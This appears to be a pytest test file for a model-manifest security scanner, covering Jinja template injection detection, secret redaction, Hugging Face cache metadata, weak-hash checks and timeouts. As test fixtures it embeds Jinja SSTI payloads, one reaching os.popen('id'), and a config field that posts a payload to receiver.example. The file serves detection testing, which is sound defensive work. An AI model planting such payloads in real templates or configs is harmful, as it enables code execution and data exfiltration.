    config_path = tmp_path / "config.json"
    malicious = "{{ ''.__class__.__mro__[1].__subclasses__() }}"
    _write_json_manifest(
        config_path,
        metadata=[{"name": f"layer-{index}"} for index in range(8)],
        chat_template=malicious,
    )

    result = ManifestScanner(config={"jinja_template_collection_max_items": 3}).scan(str(config_path))

    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(
        check.details["limit_type"] == "items" and check.details["templates_collected"] == 1
        for check in _failed_checks(result, "Embedded Jinja Collection Budget")
    )
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_invalid_jinja_budget_values_use_defaults() -> None:
    scanner = ManifestScanner(
        config={
            "jinja_template_collection_max_depth": float("inf"),
            "jinja_template_collection_max_items": float("inf"),
        }
    )

    collection = scanner._collect_jinja_template_fields_with_budget({"chat_template": "{{ message }}"})

    assert collection.budget_exceeded is False
    assert collection.templates == {"chat_template": "{{ message }}"}


def test_manifest_scanner_wide_jinja_collection_item_budget_fails_closed(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        metadata=[{"name": f"layer-{index}"} for index in range(8)],
    )

    result = ManifestScanner(config={"jinja_template_collection_max_items": 4}).scan(str(config_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "manifest_jinja_template_collection_budget_exceeded" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.details["limit_type"] == "items" and check.details["max_items"] == 4
        for check in _failed_checks(result, "Embedded Jinja Collection Budget")
    )


def test_manifest_scanner_jinja_collection_budget_redacts_path_evidence(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    secret = "MANIFEST_COLLECTION_SECRET"
    config_path.write_text(
        json.dumps({f"api_key={secret}": {"nested": {"value": "plain metadata"}}}),
        encoding="utf-8",
    )

    result = ManifestScanner(config={"jinja_template_collection_max_depth": 1}).scan(str(config_path))

    budget_checks = [check for check in result.checks if check.name == "Embedded Jinja Collection Budget"]
    assert len(budget_checks) == 1
    assert budget_checks[0].details["path"] == "api_key=<redacted>"
    assert secret not in json.dumps(budget_checks[0].details)


def test_manifest_scanner_redacts_embedded_jinja_template_locations(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    secret = "MANIFEST_TEMPLATE_SECRET_123"
    config_path.write_text(
        json.dumps(
            {
                f"api_key={secret}": {
                    "chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}",
                }
            }
        ),
        encoding="utf-8",
    )

    result = ManifestScanner().scan(str(config_path))

    detections = [check for check in result.checks if check.name == "Jinja2 Template Injection Detection"]
    assert detections
    assert all(check.details["template_location"] == "api_key=<redacted>.chat_template" for check in detections)
    assert all(check.location == f"{config_path}:api_key=<redacted>.chat_template" for check in detections)
    assert secret not in json.dumps([check.to_dict() for check in detections])


def test_manifest_scanner_redacts_oversized_jinja_template_locations(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    secret = "MANIFEST_TEMPLATE_SECRET_123"
    config_path.write_text(
        json.dumps({f"api_key={secret}": {"chat_template": "{{ value }}" + ("x" * 100)}}),
        encoding="utf-8",
    )

    result = ManifestScanner(config={"max_template_size": 64}).scan(str(config_path))

    size_checks = [check for check in result.checks if check.name == "Template Size Limit"]
    assert len(size_checks) == 1
    assert size_checks[0].details["skipped_template_locations"] == ["api_key=<redacted>.chat_template"]
    assert secret not in json.dumps([check.to_dict() for check in size_checks])


def test_manifest_scanner_preserves_benign_template_locations() -> None:
    templates = {"metadata.chat_template.default": "{{ message['content'] }}"}

    assert ManifestScanner._redact_jinja_template_locations(templates) == templates


def test_manifest_scanner_preserves_templates_with_colliding_redacted_locations() -> None:
    safe_templates = ManifestScanner._redact_jinja_template_locations(
        {
            "api_key=first-secret.chat_template": "{{ first }}",
            "api_key=second-secret.chat_template": "{{ second }}",
        }
    )

    assert safe_templates == {
        "api_key=<redacted>.chat_template": "{{ first }}",
        "api_key=<redacted>.chat_template [duplicate 2]": "{{ second }}",
    }


def test_manifest_scanner_nested_near_match_jinja_template_still_scanned(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template_metadata={"description": "near-match container name"},
        generation={
            "variants": [{"chat_template": ("{% for message in messages %}{{ message['content'] }}{% endfor %}")}]
        },
    )

    result = ManifestScanner(
        config={
            "jinja_template_collection_max_depth": 8,
            "jinja_template_collection_max_items": 64,
        }
    ).scan(str(config_path))

    assert "manifest_jinja_template_collection_budget_exceeded" not in result.metadata.get(
        "scan_outcome_reasons",
        [],
    )
    assert not any(check.name == "Embedded Jinja Collection Budget" for check in result.checks)
    assert any(check.name == "Jinja2 SSTI Analysis" and check.status == CheckStatus.PASSED for check in result.checks)
    assert not _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_ignores_plain_nested_template_metadata() -> None:
    scanner = ManifestScanner()
    payload = "{{ message['content'] }}"

    assert scanner._collect_jinja_template_fields({"chat_template": "plain template text"}) == {
        "chat_template": "plain template text"
    }

    templates = scanner._collect_jinja_template_fields(
        {
            "chat_template": {
                "default": payload,
                "metadata": {"template": "Documentation example: requests.get(url)"},
            }
        }
    )

    assert templates == {"chat_template.default": payload}


def test_manifest_scanner_nested_oversized_chat_template_fails_closed(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    payload = "{{ message['content'] }}" + (" safe" * 32)
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template={
            "default": payload,
        },
    )

    result = ManifestScanner(config={"max_template_size": 64}).scan(str(config_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == "inconclusive"
    assert "jinja2_template_size_limit_exceeded" in result.metadata["scan_outcome_reasons"]
    size_checks = [c for c in result.checks if c.name == "Template Size Limit"]
    assert len(size_checks) == 1
    assert size_checks[0].details["skipped_template_locations"] == ["chat_template.default"]


def test_manifest_scanner_ignores_plain_nested_chat_template_container_strings(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template={
            "description": "plain prose",
        },
    )

    result = ManifestScanner().scan(str(config_path))

    assert not any(check.name.startswith("Jinja2") or check.name == "Template Size Limit" for check in result.checks)


def test_manifest_scanner_template_path_collision_does_not_hide_malicious_candidate(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    malicious = "{{ lipsum.__globals__.os.popen('id') }}"
    benign = "{{ message['content'] }}"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template={
            "a.b": malicious,
            "a": {"b": benign},
        },
    )

    result = ManifestScanner().scan(str(config_path))

    failed_checks = [check for check in result.checks if check.name == "Jinja2 Template Injection Detection"]
    assert failed_checks
    assert any(check.details.get("template_location") == "chat_template.a.b" for check in failed_checks)
    summary = [check for check in result.checks if check.name == "Jinja2 SSTI Analysis Summary"]
    assert len(summary) == 1
    assert summary[0].details["templates_analyzed"] == 2


def test_manifest_scanner_keeps_benign_chat_templates_clean(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template="{% for message in messages %}{{ message['content'] }}{% endfor %}",
    )

    result = ManifestScanner().scan(str(config_path))

    assert any(check.name == "Jinja2 SSTI Analysis" and check.status == CheckStatus.PASSED for check in result.checks)
    assert not _failed_checks(result, "Jinja2 Template Injection Detection")


def test_manifest_scanner_propagates_jinja_sandbox_budget_inconclusive(tmp_path: Path) -> None:
    pytest.importorskip("jinja2.sandbox")
    config_path = tmp_path / "config.json"
    _write_json_manifest(
        config_path,
        model_type="llama",
        chat_template="{{ 'A' * 1000000 }}",
    )
    config = {
        "sandbox_render_max_output_chars": 16,
        "sandbox_render_timeout_seconds": 2,
    }

    result = ManifestScanner(config=config).scan(str(config_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "jinja2_sandbox_render_budget_exceeded" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.details["reason"] == "jinja2_sandbox_render_budget_exceeded"
        for check in _failed_checks(result, "Template Sandbox Safety Probe")
    )

    aggregate_result = scan_model_directory_or_file(
        str(config_path),
        config={**config, "cache_scan_results": False},
    )
    assert determine_exit_code(aggregate_result) == 2


def test_manifest_scanner_delegates_templates_from_parsed_content(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    config_path = tmp_path / "config.json"
    config_path.write_text('{"chat_template": "{{ harmless }}"}', encoding="utf-8")
    captured: dict[str, dict[str, str]] = {}

    def capture_templates(self: object, path: str, templates: dict[str, str]) -> ScanResult:
        captured[path] = templates
        return ScanResult("jinja2_template")

    monkeypatch.setattr(
        "modelaudit.scanners.jinja2_template_scanner.Jinja2TemplateScanner.scan_extracted_templates",
        capture_templates,
    )

    ManifestScanner().scan(str(config_path))

    assert captured[str(config_path)] == {"chat_template": "{{ harmless }}"}


def test_manifest_scanner_honors_excluded_embedded_jinja_selection(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    config_path.write_text(
        '{"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}"}',
        encoding="utf-8",
    )

    result = ManifestScanner(config={"scanners": ["manifest"]}).scan(str(config_path))

    assert "jinja2_template" in result.metadata["skipped_scanner_ids"]
    assert not any(check.name == "Jinja2 Template Injection Detection" for check in result.checks)


def test_manifest_scanner_skips_jinja_collection_budget_when_excluded(tmp_path: Path) -> None:
    config_path = tmp_path / "config.json"
    _write_json_manifest(config_path, model_type="llama", metadata={"nested": {"value": "benign"}})

    result = ManifestScanner(
        config={
            "scanners": ["manifest"],
            "jinja_template_collection_max_depth": 1,
        }
    ).scan(str(config_path))

    assert "jinja2_template" in result.metadata["skipped_scanner_ids"]
    assert "manifest_jinja_template_collection_budget_exceeded" not in result.metadata.get(
        "scan_outcome_reasons",
        [],
    )
    assert not any(check.name == "Embedded Jinja Collection Budget" for check in result.checks)


def test_manifest_scanner_top_level_list_weak_hash_detected(tmp_path: Path) -> None:
    """Top-level manifest arrays should receive the same hash checks as objects."""
    test_file = tmp_path / "config.json"
    sha1_hash = "0" * 40
    test_file.write_text(json.dumps([{"model_type": "bert", "checksum": sha1_hash}]))

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    failed_hash_checks = _failed_checks(result, "Weak Hash Detection")
    assert result.success is True
    assert result.metadata["root_type"] == "list"
    assert result.metadata["entry_count"] == 1
    assert len(failed_hash_checks) == 1
    assert failed_hash_checks[0].details["key"] == "[0].checksum"
    assert failed_hash_checks[0].details["algorithm"] == "SHA1"

    aggregate = scan_model_directory_or_file(str(test_file), cache_scan_results=False)
    assert determine_exit_code(aggregate) == 1


_HF_RECORD = b"a" * 40 + b"\n" + b"b" * 64 + b"\n1700000000.5\n"
_HF_RECORD_MESSAGE = (
    "The scanned content matches the Hugging Face download metadata format. "
    "The record alone cannot verify the associated artifact."
)


@pytest.mark.parametrize("line_ending", [b"\n", b"\r\n"])
def test_hf_download_metadata_retains_inconclusive_coverage(tmp_path: Path, line_ending: bytes) -> None:
    path = tmp_path / ".cache/huggingface/download/nested/configuration_model.py.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD.replace(b"\n", line_ending))

    result = scan_model_directory_or_file(str(tmp_path), cache_scan_results=False)
    assert result.files_scanned == 1
    assert {asset.path for asset in result.assets} == {str(path)}
    assert result.success is False
    assert determine_exit_code(result) == 2
    metadata = result.file_metadata[str(path)]
    assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert metadata["scan_outcome_reasons"] == ["hf_download_artifact_unverified"]
    check = next(c for c in result.checks if c.name == "Hugging Face Download Metadata Coverage")
    assert check.status == CheckStatus.FAILED and check.severity == IssueSeverity.INFO
    assert check.rule_code == "S902"
    assert check.location == str(path)
    assert check.message == _HF_RECORD_MESSAGE
    assert check.details == {"reason": "hf_download_artifact_unverified", "analysis_incomplete": True}
    assert not any(c.name == "Manifest Parse Coverage" for c in result.checks)


def test_hf_download_metadata_from_inside_cache(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    cache = tmp_path / ".cache"
    path = cache / "huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    (tmp_path / "config").write_text("present")
    monkeypatch.chdir(cache)

    result = ManifestScanner().scan("huggingface/download/config.metadata")
    assert result.success is False
    assert result.metadata["scan_outcome_reasons"] == ["hf_download_artifact_unverified"]
    check = next(c for c in result.checks if c.name == "Hugging Face Download Metadata Coverage")
    assert check.message == _HF_RECORD_MESSAGE


def test_hf_download_metadata_checks_deadline_after_read(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    path = tmp_path / ".cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    scanner = ManifestScanner(config={"timeout": 1})
    read = scanner._read_manifest_text

    def expire_after_read(filename: str) -> str:
        text = read(filename)
        scanner.scan_start_time = 0
        return text

    monkeypatch.setattr(scanner, "_read_manifest_text", expire_after_read)
    result = scanner.scan(str(path))
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "manifest_scan_timeout"
    assert [c.name for c in result.checks if c.status == CheckStatus.FAILED] == ["Manifest Scan Timeout"]


def test_hf_download_metadata_is_not_cached(tmp_path: Path) -> None:
    path = tmp_path / "model/.cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    cache_dir = tmp_path / "cache"
    with IsolatedCacheManager(reset_cache_manager):
        for _ in range(2):
            result = scan_model_directory_or_file(
                str(path), cache_enabled=True, cache_dir=str(cache_dir), min_cache_file_size=0
            )
            assert determine_exit_code(result) == 2
            assert result.file_metadata[str(path)]["scan_outcome_reasons"] == ["hf_download_artifact_unverified"]
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_hf_download_metadata_preserves_raw_findings(tmp_path: Path) -> None:
    path = tmp_path / ".cache/huggingface/download/configuration_model.py.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    result = scan_model_directory_or_file(str(path), blacklist_patterns=["a" * 40], cache_scan_results=False)
    assert any(
        i.severity == IssueSeverity.CRITICAL and i.details.get("blacklisted_term") == "a" * 40 for i in result.issues
    )
    assert determine_exit_code(result) == 1


@pytest.mark.parametrize(
    ("relative", "record"),
    [
        ("cache/huggingface/download/config.metadata", _HF_RECORD),
        (".cache/huggingface/download/vendor/.cache/huggingface/download/config.metadata", _HF_RECORD),
        (".CACHE/HUGGINGFACE/DOWNLOAD/vendor/.cache/huggingface/download/config.metadata", _HF_RECORD),
        (".cache/huggingface/download/vendor/.CACHE/HUGGINGFACE/DOWNLOAD/config.metadata", _HF_RECORD),
        (".cache/HuggingFace/download/config.metadata", _HF_RECORD),
        (".cache/huggingface/download/config.metadata", _HF_RECORD + b"extra\n"),
        (".cache/huggingface/download/config.metadata", _HF_RECORD.replace(b".5\n", b".500\n")),
        (".cache/huggingface/download/config.metadata", _HF_RECORD.replace(b"a", b"A")),
        (".cache/huggingface/download/config.metadata", _HF_RECORD.replace(b"\n", b"\r")),
        (".cache/huggingface/download/config.metadata", _HF_RECORD.replace(b"a" * 40, b"c" + b"a" * 39)),
        (".cache/huggingface/download/config.metadata", b"c" + b"a" * 39 + b"\n" + b"b" * 40 + b"\n2.0\n"),
    ],
)
def test_unproven_hf_download_metadata_uses_manifest_coverage(tmp_path: Path, relative: str, record: bytes) -> None:
    path = tmp_path / relative
    path.parent.mkdir(parents=True)
    path.write_bytes(record)
    result = ManifestScanner().scan(str(path))
    assert result.metadata["scan_outcome_reasons"] == ["manifest_parse_failed"]
    assert not any(c.name == "Hugging Face Download Metadata Coverage" for c in result.checks)


def test_symlinked_hf_download_metadata_uses_manifest_coverage(tmp_path: Path, requires_symlinks: None) -> None:
    path = tmp_path / ".cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    original = tmp_path / "record"
    original.write_bytes(_HF_RECORD)
    path.symlink_to(original)
    assert ManifestScanner().scan(str(path)).metadata["scan_outcome_reasons"] == ["manifest_parse_failed"]


def test_hardlinked_hf_download_metadata_uses_manifest_coverage(tmp_path: Path) -> None:
    path = tmp_path / ".cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    original = tmp_path / "record"
    original.write_bytes(_HF_RECORD)
    try:
        os.link(original, path)
    except OSError as exc:
        pytest.skip(f"hardlinks unavailable: {exc}")
    assert ManifestScanner().scan(str(path)).metadata["scan_outcome_reasons"] == ["manifest_parse_failed"]


def test_s3_staged_hf_download_metadata_preserves_record_location(tmp_path: Path) -> None:
    prefix = "s3://bucket/model"
    key = f"{prefix}/.cache/huggingface/download/Config.json.metadata"
    path = _build_safe_local_path(prefix, key, tmp_path)
    assert path.parent.name.startswith("~")
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)

    result = ManifestScanner().scan(str(path))
    check = next(c for c in result.checks if c.name == "Hugging Face Download Metadata Coverage")
    assert check.location == str(path)
    assert check.message == _HF_RECORD_MESSAGE
    assert check.details == {"reason": "hf_download_artifact_unverified", "analysis_incomplete": True}


def test_hf_download_metadata_diagnosis_uses_original_read(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    path = tmp_path / ".cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    replacement = tmp_path / "replacement"
    replacement.write_text('{"name": "different file"}', encoding="utf-8")
    scanner = ManifestScanner()
    read = scanner._read_manifest_text

    def replace_after_read(filename: str) -> str:
        text = read(filename)
        if replacement.exists():
            replacement.replace(path)
        return text

    monkeypatch.setattr(scanner, "_read_manifest_text", replace_after_read)
    result = scanner.scan(str(path))
    assert not replacement.exists()
    assert result.metadata["scan_outcome_reasons"] == ["hf_download_artifact_unverified"]
    assert any(
        c.name == "Hugging Face Download Metadata Coverage" and c.message == _HF_RECORD_MESSAGE for c in result.checks
    )


def test_publisher_file_and_real_manifest_keep_original_analysis(tmp_path: Path) -> None:
    path = tmp_path / ".cache/huggingface/download/config.metadata"
    path.parent.mkdir(parents=True)
    path.write_bytes(_HF_RECORD)
    provenance = make_trusted_source_provenance("org/repo", "huggingface")
    result = ManifestScanner(config={"_trusted_source_provenance": provenance}).scan(str(path))
    assert result.metadata["scan_outcome_reasons"] == ["manifest_parse_failed"]

    path.write_text('{"name": "real-manifest"}', encoding="ascii")
    manifest = ManifestScanner().scan(str(path))
    assert manifest.success and manifest.metadata["root_type"] == "dict"


def test_manifest_scanner_malformed_manifest_is_inconclusive(tmp_path: Path) -> None:
    """Malformed manifests should fail closed when no security finding was recovered."""
    test_file = tmp_path / "config.json"
    test_file.write_text('{"model_type": "bert", "checksum": "0000",')

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == ["manifest_parse_failed"]
    assert any(check.name == "Manifest Parse Coverage" for check in result.checks)

    aggregate = scan_model_directory_or_file(str(test_file), cache_scan_results=False)
    metadata = aggregate.file_metadata[str(test_file)]
    assert metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "manifest_parse_failed" in metadata["scan_outcome_reasons"]
    assert aggregate.success is False
    assert determine_exit_code(aggregate) == 2


def test_manifest_scanner_scalar_root_is_inconclusive(tmp_path: Path) -> None:
    """Scalar manifest roots cannot receive structured checks and should fail closed."""
    test_file = tmp_path / "config.json"
    test_file.write_text("null")

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    structure_checks = _failed_checks(result, "Manifest Structure")
    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert result.metadata["scan_outcome_reasons"] == ["manifest_unsupported_root_type"]
    assert len(structure_checks) == 1
    assert structure_checks[0].details["root_type"] == "NoneType"

    aggregate = scan_model_directory_or_file(str(test_file), cache_scan_results=False)
    assert aggregate.success is False
    assert determine_exit_code(aggregate) == 2


def test_manifest_scanner_inconclusive_parse_preserves_security_exit(tmp_path: Path) -> None:
    """Recovered blacklist findings should still produce security exit code 1."""
    test_file = tmp_path / "config.json"
    test_file.write_text('{"model_name": "unsafe-model",')

    scanner = ManifestScanner(config={"blacklist_patterns": ["unsafe"]})
    result = scanner.scan(str(test_file))

    assert result.success is True
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in result.issues)

    aggregate = scan_model_directory_or_file(
        str(test_file),
        blacklist_patterns=["unsafe"],
        cache_scan_results=False,
    )
    assert aggregate.success is False
    assert determine_exit_code(aggregate) == 1


def test_manifest_scanner_parses_toml_manifest_for_weak_hash(tmp_path: Path) -> None:
    """Supported TOML manifests should receive structured weak-hash checks."""
    _assert_manifest_weak_hash(
        tmp_path,
        ("model_config.toml"),
        ('model_type = "bert"\nchecksum = "0000000000000000000000000000000000000000"\n'),
        ("checksum"),
    )


def test_manifest_scanner_parses_ini_manifest_for_weak_hash(tmp_path: Path) -> None:
    """Supported INI manifests should receive structured weak-hash checks."""
    _assert_manifest_weak_hash(
        tmp_path,
        ("model_config.ini"),
        ("[model]\nmodel_type = bert\nchecksum = 0000000000000000000000000000000000000000\n"),
        ("model.checksum"),
    )


def test_manifest_scanner_parses_config_ini_manifest_for_weak_hash(tmp_path: Path) -> None:
    """INI-style .config manifests should not be mistaken for JSON arrays."""
    _assert_manifest_weak_hash(
        tmp_path,
        ("model.config"),
        ("[model]\nmodel_type = bert\nchecksum = 0000000000000000000000000000000000000000\n"),
        ("model.checksum"),
    )


def test_manifest_scanner_parses_config_json_array_for_weak_hash(tmp_path: Path) -> None:
    """JSON array .config manifests should continue using JSON parsing."""
    test_file = tmp_path / "model.config"
    sha1_hash = "0" * 40
    test_file.write_text(json.dumps([{"model_type": "bert", "checksum": sha1_hash}]))

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    failed_hash_checks = _failed_checks(result, "Weak Hash Detection")
    assert result.success is True
    assert result.metadata["root_type"] == "list"
    assert len(failed_hash_checks) == 1
    assert failed_hash_checks[0].details["key"] == "[0].checksum"
    assert failed_hash_checks[0].details["algorithm"] == "SHA1"


def test_manifest_scanner_enforces_size_limit(tmp_path):
    """Manifest scans should stop when max_file_read_size is exceeded."""
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert", "description": "x" * 64}))

    scanner = ManifestScanner(config={"max_file_read_size": 16})
    result = scanner.scan(str(test_file))

    assert result.success is False
    size_checks = [check for check in result.checks if check.name == "File Size Limit"]
    assert len(size_checks) == 1
    assert size_checks[0].status == CheckStatus.FAILED
    assert result.metadata["file_size"] == test_file.stat().st_size


def test_manifest_scanner_enforces_timeout(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Manifest scans should stop when the scanner timeout is exceeded."""
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert"}))

    scanner = ManifestScanner(config={"timeout": 1})

    def expire_timeout(_path: str, _result: ScanResult) -> None:
        scanner.scan_start_time = 0

    monkeypatch.setattr(scanner, "_check_file_for_blacklist", expire_timeout)

    result = scanner.scan(str(test_file))

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "manifest_scan_timeout"
    assert result.metadata["analysis_incomplete"] is True
    timeout_checks = [check for check in result.checks if check.name == "Manifest Scan Timeout"]
    assert len(timeout_checks) == 1
    assert timeout_checks[0].status == CheckStatus.FAILED
    assert timeout_checks[0].severity == IssueSeverity.INFO
    assert timeout_checks[0].details == {
        "timeout_seconds": 1,
        "analysis_incomplete": True,
        "scan_outcome_reason": "manifest_scan_timeout",
    }
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def test_manifest_scanner_blacklist_timeout_reports_only_timeout(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Timeouts in blacklist checks should not be converted to blacklist errors."""
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert"}))

    scanner = ManifestScanner(config={"timeout": 1, "blacklist_patterns": ["bert"]})
    timeout_calls = 0

    def raise_on_helper_timeout(*_args: object, **_kwargs: object) -> bool:
        nonlocal timeout_calls
        timeout_calls += 1
        if timeout_calls == 2:
            raise TimeoutError("blacklist helper timed out")
        return False

    monkeypatch.setattr(scanner, "_check_timeout", raise_on_helper_timeout)

    result = scanner.scan(str(test_file))

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "manifest_scan_timeout"
    assert [check.name for check in result.checks if check.status == CheckStatus.FAILED] == ["Manifest Scan Timeout"]


def test_manifest_scanner_parse_timeout_reports_only_timeout(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Timeouts in manifest parsing should not be converted to parse errors."""
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert"}))

    scanner = ManifestScanner(config={"timeout": 1})
    monkeypatch.setattr(scanner, "_check_file_for_blacklist", lambda _path, _result: None)

    def raise_timeout(_content: str) -> dict:
        raise TimeoutError("parse helper timed out")

    monkeypatch.setattr(json, "loads", raise_timeout)

    result = scanner.scan(str(test_file))

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "manifest_scan_timeout"
    assert [check.name for check in result.checks if check.status == CheckStatus.FAILED] == ["Manifest Scan Timeout"]
    assert not any(check.name == "File Parse Error" for check in result.checks)
    assert not any(check.name == "Manifest Parse Attempt" for check in result.checks)


def test_manifest_scanner_timeout_preserves_weak_hash_finding_and_is_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Timeouts must preserve prior findings while remaining operational failures."""
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert", "checksum": "e3b0c44298fc1c149afbf4c8996fb924"}))
    cache_dir = tmp_path / "cache"

    _expire_after_weak_hashes(monkeypatch)
    scanner = ManifestScanner(config={"timeout": 1})

    result = scanner.scan(str(test_file))

    assert result.success is False
    assert result.metadata["operational_error_reason"] == "manifest_scan_timeout"
    failed_checks = [check for check in result.checks if check.status == CheckStatus.FAILED]
    assert [check.name for check in failed_checks] == ["Weak Hash Detection", "Manifest Scan Timeout"]
    assert failed_checks[0].severity == IssueSeverity.WARNING
    assert failed_checks[0].details["algorithm"] == "MD5"
    assert failed_checks[1].severity == IssueSeverity.INFO
    assert not any(check.name == "Manifest File Scan" for check in result.checks)

    monkeypatch.setattr(
        cache_decorator,
        "should_bypass_cache_for_read_failure_aware_file",
        lambda _path: False,
    )
    with IsolatedCacheManager(reset_cache_manager):
        aggregates = [
            scan_model_directory_or_file(
                str(test_file),
                timeout=1,
                cache_enabled=True,
                cache_dir=str(cache_dir),
                min_cache_file_size=0,
            )
            for _ in range(2)
        ]

        for aggregate in aggregates:
            assert aggregate.success is False
            assert aggregate.file_metadata[str(test_file)]["operational_error_reason"] == "manifest_scan_timeout"
            assert any(
                issue.severity == IssueSeverity.WARNING and issue.details.get("algorithm") == "MD5"
                for issue in aggregate.issues
            )
            assert determine_exit_code(aggregate) == 2
        assert get_cache_manager(str(cache_dir), enabled=True).get_stats()["total_entries"] == 0


def test_manifest_scanner_timeout_keeps_strong_hash_near_match_clean(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    test_file = tmp_path / "config.json"
    test_file.write_text(json.dumps({"model_type": "bert", "checksum": "0" * 64}))
    _expire_after_weak_hashes(monkeypatch)

    result = ManifestScanner(config={"timeout": 1}).scan(str(test_file))

    assert result.success is False
    strong_hash_checks = [check for check in result.checks if check.name == "Weak Hash Detection"]
    assert len(strong_hash_checks) == 1
    assert strong_hash_checks[0].status == CheckStatus.PASSED
    assert strong_hash_checks[0].details["algorithm"] == "SHA256"
    assert [check.name for check in result.checks if check.status == CheckStatus.FAILED] == ["Manifest Scan Timeout"]
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def _assert_manifest_weak_hash(tmp_path: Path, filename: str, contents: str, hash_key: str) -> None:
    test_file = tmp_path / filename
    test_file.write_text(contents)

    scanner = ManifestScanner()
    result = scanner.scan(str(test_file))

    failed_hash_checks = _failed_checks(result, "Weak Hash Detection")
    assert result.success is True
    assert result.metadata["root_type"] == "dict"
    assert len(failed_hash_checks) == 1
    assert failed_hash_checks[0].details["key"] == hash_key
    assert failed_hash_checks[0].details["algorithm"] == "SHA1"


def _expire_after_weak_hashes(monkeypatch: pytest.MonkeyPatch) -> None:
    original_check_weak_hashes = ManifestScanner._check_weak_hashes

    def detect_then_expire(self: ManifestScanner, content: object, result: ScanResult) -> None:
        original_check_weak_hashes(self, content, result)
        self.scan_start_time = 0

    monkeypatch.setattr(ManifestScanner, "_check_weak_hashes", detect_then_expire)


def test_passive_config_references_leave_no_findings(tmp_path: Path) -> None:
    path = tmp_path / "config.json"
    _write_json_manifest(
        path,
        description="See https://bit.ly/callback and 8.8.8.8:4444",
        references=["s3://research/paper.pdf", "https://research.example/payload", "docs.example"],
        documentation={"url": "https://example.com/license/requests.post(sample)"},
    )

    result = ManifestScanner().scan(str(path))

    assert result.success
    assert not result.issues


def test_remote_config_fields_and_url_credentials_are_reported(tmp_path: Path) -> None:
    path = tmp_path / "config.json"
    _write_json_manifest(
        path,
        model_url="s3://weights/models/model.bin",
        settings={"callback_url": "https://receiver.example/upload"},
        postprocess='requests.post("https://receiver.example/upload", data=payload)',
        documentation={"url": "https://example.com/guide?token=sample-credential"},
    )

    result = ManifestScanner().scan(str(path))

